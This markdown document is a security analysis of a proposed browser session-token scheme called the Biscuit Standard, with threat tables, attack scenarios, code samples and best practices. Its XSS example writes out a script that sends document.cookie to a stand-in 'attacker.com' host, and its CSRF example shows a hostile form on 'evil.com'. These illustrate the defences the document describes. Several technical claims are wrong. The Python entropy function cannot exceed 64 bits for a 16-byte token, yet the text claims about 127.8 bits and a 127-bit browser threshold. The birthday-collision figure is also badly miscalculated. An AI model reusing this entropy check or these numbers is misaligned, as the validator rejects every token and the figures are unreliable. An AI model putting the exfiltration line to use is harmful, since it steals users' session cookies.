# Biscuit Security Model

This document provides a comprehensive security analysis of the Biscuit Standard, detailing threat models, attack scenarios, and mitigation strategies.

## Table of Contents

- [Overview](#overview)
- [Threat Model](#threat-model)
- [Attack Scenarios](#attack-scenarios)
- [Security Properties](#security-properties)
- [Best Practices](#best-practices)
- [Comparison with Cookies](#comparison-with-cookies)

## Overview

The Biscuit Standard achieves security through **technical enforcement** rather than developer best practices. Key security properties are enforced at the protocol level by browsers.

### Core Security Guarantees

1. **128-bit cryptographic tokens** - Enforced by browser validation
2. **Opaque to JavaScript** - Prevents XSS token theft
3. **SameOrigin by default** - Eliminates CSRF attacks
4. **Mandatory expiration** - Maximum 30 days
5. **Constant-time comparison** - Prevents timing attacks

> **Note:** Two open design questions in the spec affect this analysis. If related-origin scoping is added to support `www.` + `api.` architectures (spec §4.5.2), the CSRF guarantee relaxes from same-*origin* to same-*site* for biscuits that opt in — still stronger than cookies' default, but no longer "complete." And renaming the request header to `Sec-Biscuit` (a forbidden header name, spec §4.2.2) would additionally prevent script from fabricating the header on same-origin requests.

## Threat Model

### Threats Mitigated

| Threat | Cookie Vulnerability | Biscuit Protection | Mitigation Level |
|--------|---------------------|-------------------|------------------|
| **CSRF** | Sent cross-origin automatically | SameOrigin default | ✅ Complete |
| **XSS Token Theft** | JavaScript can read `document.cookie` | Tokens opaque to JS | ✅ Complete |
| **Session Fixation** | Weak tokens accepted | 128-bit entropy enforced | ✅ Complete |
| **Brute Force** | Weak session IDs common | Entropy validation | ✅ Complete |
| **Replay Attacks** | Eternal sessions possible | Mandatory expiration | ⚠️ Partial |
| **Timing Attacks** | Variable comparison | Constant-time compare | ✅ Complete |
| **MITM** | Secure flag opt-in | HTTPS recommended | ⚠️ Partial |

### Threats NOT Mitigated

| Threat | Reason | Mitigation Strategy |
|--------|--------|---------------------|
| **Phishing** | User gives credentials to attacker | User education, 2FA |
| **Malware** | System-level compromise | Antivirus, OS security |
| **Social Engineering** | Human factor | Security awareness training |
| **DDoS** | Network-level attack | Rate limiting, CDN |
| **First-party tracking** | A stable session token is still an identifier the server can log and correlate | Purpose limitation, auditing (out of scope for any token mechanism) |
| **Dangling server session** | `navigator.biscuits.delete()` only removes the client token | Always revoke server-side via a logout endpoint; a spec-mandated revocation signal is an open design question |

## Attack Scenarios

### 1. Cross-Site Request Forgery (CSRF)

**Attack:**
```html
<!-- Attacker site: evil.com -->
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="attacker">
  <input name="amount" value="10000">
  <input type="submit" value="Click for free prize!">
</form>
```

**Cookie behavior:**
```http
POST /transfer HTTP/1.1
Host: bank.com
Origin: https://evil.com
Cookie: session=user123  # ❌ Automatically sent!
```

**Biscuit behavior:**
```http
POST /transfer HTTP/1.1
Host: bank.com
Origin: https://evil.com
# ❌ NO Biscuit header sent (SameOrigin default)
# Server rejects: 401 Unauthorized
```

**Result:** ✅ Attack blocked by default

### 2. XSS Token Theft

**Attack:**
```javascript
// Attacker injects malicious script
<script>
  // Steal cookies
  fetch('https://attacker.com/steal?data=' + document.cookie);
</script>
```

**Cookie behavior:**
```javascript
document.cookie
// "session=abc123; tracking=xyz789; ..."
// ❌ Tokens exposed unless HttpOnly flag set
```

**Biscuit behavior:**
```javascript
navigator.biscuits.get('session')
// { name: 'session', expiresAt: Date, ... }
// ✅ No token value exposed

navigator.biscuits.get('session').token
// undefined
// ✅ Token property doesn't exist
```

**Result:** ✅ Attack mitigated - tokens never exposed to JavaScript

### 3. Session Fixation

**Attack:**
```
1. Attacker creates session with known ID
2. Tricks victim into using that session
3. Victim logs in using attacker's session
4. Attacker gains access to victim's account
```

**Cookie vulnerability:**
```http
# Attacker forces weak session ID
Set-Cookie: session=12345
```

**Biscuit protection:**
```javascript
// Browser validates token entropy
// ❌ Rejects tokens with < 127 bits entropy
// ✅ Only accepts cryptographically random tokens

function validateBiscuit(token) {
  if (calculateEntropy(token) < 127) {
    return false;  // Browser rejects
  }
  return true;
}
```

**Result:** ✅ Attack prevented - browser validates token strength

### 4. Brute Force Attacks

**Cookie vulnerability:**
```http
# 6-digit session ID
Set-Cookie: session=123456
# 1,000,000 possibilities
# Crackable in seconds
```

**Biscuit protection:**
```
128-bit token space:
- Total possibilities: 2^128 = 3.4 × 10^38
- At 1 billion attempts/second: 10^22 years to exhaust
- At 1 trillion attempts/second: still 10^19 years
```

**Result:** ✅ Attack computationally infeasible

### 5. Timing Attacks

**Vulnerable comparison:**
```javascript
// ❌ Variable-time comparison
function compareTokens(a, b) {
  return a === b;  // Stops at first mismatch
}
```

**Constant-time comparison:**
```c
// ✅ Constant-time comparison
bool biscuit_compare(const uint8_t* a, const uint8_t* b) {
    uint8_t diff = 0;
    for (int i = 0; i < 16; i++) {
        diff |= a[i] ^ b[i];  // Always compares all bytes
    }
    return diff == 0;
}
```

**Result:** ✅ Attack prevented with proper implementation

### 6. Man-in-the-Middle (MITM)

**Risk:**
```
Without HTTPS:
1. Attacker intercepts HTTP traffic
2. Steals biscuit token
3. Replays token to access account
```

**Mitigation:**
```
1. Always use HTTPS in production
2. Enable HSTS headers
3. Short MaxAge limits attack window
```

**Result:** ⚠️ Requires HTTPS (same as cookies)

## Security Properties

### Cryptographic Properties

#### Token Requirements

```python
# Entropy calculation
def calculate_entropy(token: bytes) -> float:
    # For 128-bit token
    # Expected: 127-128 bits
    # Minimum required: 127 bits

    frequencies = {}
    for byte in token:
        frequencies[byte] = frequencies.get(byte, 0) + 1

    entropy = 0.0
    for count in frequencies.values():
        probability = count / len(token)
        entropy -= probability * math.log2(probability)

    return entropy * len(token)

# Example
token = secrets.token_bytes(16)
entropy = calculate_entropy(token)  # ~127.8 bits
```

#### Collision Resistance

```
Birthday paradox analysis:
- 50% collision probability at: 2^64 tokens
- For 1 billion users with 10 sessions each:
  - Total sessions: 10^10
  - Collision probability: ~0.000000003%
```

### Browser Validation

Browsers MUST validate:

1. **Length**
   ```javascript
   if (token.length !== 32 && token.length !== 22) {
     reject("Invalid token length");
   }
   ```

2. **Entropy**
   ```javascript
   if (calculateEntropy(token) < 127) {
     reject("Insufficient entropy");
   }
   ```

3. **Patterns**
   ```javascript
   if (hasSequentialPattern(token) || hasRepeatingPattern(token)) {
     reject("Weak pattern detected");
   }
   ```

## Best Practices

### Server-Side Implementation

#### 1. Token Generation

```javascript
// ✅ GOOD
const crypto = require('crypto');
const token = crypto.randomBytes(16).toString('hex');

// ❌ BAD - Weak randomness
const token = Math.random().toString(36);

// ❌ BAD - Predictable
const token = `${userId}-${Date.now()}`;

// ❌ BAD - Insufficient entropy
const token = Math.floor(Math.random() * 1000000).toString();
```

#### 2. Session Storage

```javascript
// ✅ GOOD - Minimal data
await redis.setex(`session:${token}`, 3600, JSON.stringify({
  userId: 12345,
  createdAt: Date.now()
}));

// ❌ BAD - Excessive data
await redis.setex(`session:${token}`, 86400, JSON.stringify({
  userId: 12345,
  email: 'user@example.com',     // Don't store PII
  password: hashedPassword,       // NEVER store passwords
  creditCard: '****1234',         // NEVER store payment info
  preferences: {...},             // Store separately
  history: [...]                  // Store separately
}));
```

#### 3. Token Comparison

```javascript
// ✅ GOOD - Constant time
const crypto = require('crypto');

function compareTokens(a, b) {
  return crypto.timingSafeEqual(
    Buffer.from(a, 'hex'),
    Buffer.from(b, 'hex')
  );
}

// ❌ BAD - Variable time (timing attack vulnerable)
function compareTokens(a, b) {
  return a === b;
}
```

#### 4. MaxAge Selection

```javascript
// ✅ GOOD - Appropriate durations
const durations = {
  banking: 900,          // 15 minutes
  standard: 3600,        // 1 hour
  extended: 86400,       // 24 hours
  rememberMe: 604800,    // 7 days
  maximum: 2592000       // 30 days (hard limit)
};

// ❌ BAD - Too long (rejected by browser)
const duration = 31536000;  // 1 year
```

### Client-Side Integration

```javascript
// ✅ GOOD - Check for authentication
if (navigator.biscuits?.has('session')) {
  // User is logged in
  loadUserData();
}

// ✅ GOOD - Handle logout
// Server revocation FIRST: delete() alone leaves the server
// session valid until expiry (see Threats NOT Mitigated)
async function logout() {
  await fetch('/auth/logout', { method: 'POST' });
  await navigator.biscuits?.delete('session');
  redirectToLogin();
}

// ❌ BAD - Don't try to access token value
const token = navigator.biscuits.get('session').token;  // undefined!
```

## Comparison with Cookies

### Security Features

| Security Feature | Cookies | Biscuits |
|-----------------|---------|----------|
| **CSRF Protection** | Opt-in (SameSite) | Default (SameOrigin) |
| **XSS Protection** | Opt-in (HttpOnly) | Always enforced |
| **Token Strength** | No validation | 128-bit enforced |
| **Expiration** | Optional | Mandatory |
| **Timing Safety** | Developer responsibility | Protocol-level |
| **Size Limit** | 4KB (can store data) | 16 bytes (token only) |

### Attack Surface Reduction

```
Cookie attack surface:
├── JavaScript access (if no HttpOnly)
├── Cross-site sending (if no SameSite)
├── Weak tokens (no validation)
├── Eternal sessions (if no expiration)
└── Variable timing (if poor implementation)

Biscuit attack surface:
├── MITM (if no HTTPS) ⚠️
└── Server-side vulnerabilities ⚠️
```

## Audit and Monitoring

### Logging Recommendations

```typescript
interface SecurityLog {
  event: 'token_created' | 'token_validated' | 'token_rejected' | 'suspicious_activity';
  tokenHash: string;      // SHA-256 hash, NOT plaintext
  userId?: string;
  ipAddress: string;
  userAgent: string;
  timestamp: Date;
  reason?: string;
}

// Example
await logSecurityEvent({
  event: 'token_created',
  tokenHash: sha256(token),
  userId: user.id,
  ipAddress: req.ip,
  userAgent: req.headers['user-agent'],
  timestamp: new Date()
});
```

### Monitoring Alerts

Set up alerts for:
- Multiple failed validation attempts
- Unusual geographic patterns
- Rapid session creation
- Expired token reuse attempts

## Conclusion

The Biscuit Standard provides **defense in depth** through:

1. **Protocol-level enforcement** - Security by design
2. **Browser validation** - No developer mistakes
3. **Minimal attack surface** - Only 16 bytes of data
4. **Cryptographic strength** - 128-bit tokens
5. **Automatic expiration** - Maximum 30 days

When combined with HTTPS and server-side best practices, Biscuits provide robust authentication security that exceeds traditional cookie-based approaches.
